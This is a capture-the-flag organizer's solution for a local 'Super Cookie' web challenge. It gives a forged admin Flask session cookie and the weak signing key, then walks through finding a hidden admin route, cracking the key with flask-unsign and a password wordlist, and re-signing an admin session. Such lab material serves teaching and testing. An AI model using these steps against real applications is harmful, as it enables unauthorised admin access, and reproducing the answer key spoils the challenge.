# Super Cookie organizer solution

## Quick cookie check

Open this hidden administrator page:

`http://127.0.0.1:3000/admin/8f14e45f-ea9d-4b21-9c6d-62f8f7a6c311`

In the browser developer tools, open **Application** or **Storage**, select the
cookie for `127.0.0.1`, edit the `session` cookie, and paste this as its value:

```text
eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0.ar1XMQ.dKXuvhaz_WoU2_rEwGTjjx0jOMk
```

Refresh the page to display the flag. This cookie is signed with the deployed
organizer key `secret123`.

## Intended solution

1. Open `/robots.txt` and discover:
   `/admin/8f14e45f-ea9d-4b21-9c6d-62f8f7a6c311`
2. Visit that path and copy the new `session` cookie.
3. Decode it:

   ```sh
   flask-unsign --decode --cookie '<COOKIE>'
   ```

   It contains `{"role":"guest","username":"visitor"}`.
4. Crack the weak signing key with a common password list:

   ```sh
   flask-unsign --unsign --cookie '<COOKIE>' --wordlist /usr/share/wordlists/rockyou.txt
   ```

   The key is `secret123`.
5. Sign an administrator session:

   ```sh
   flask-unsign --sign --cookie "{'username':'admin','role':'admin'}" --secret secret123
   ```

6. Replace the browser's `session` cookie and refresh the hidden admin page.

The flag is supplied through Docker's required `FLAG` environment variable; the
weak signing key and hidden-route identifier use the challenge defaults.
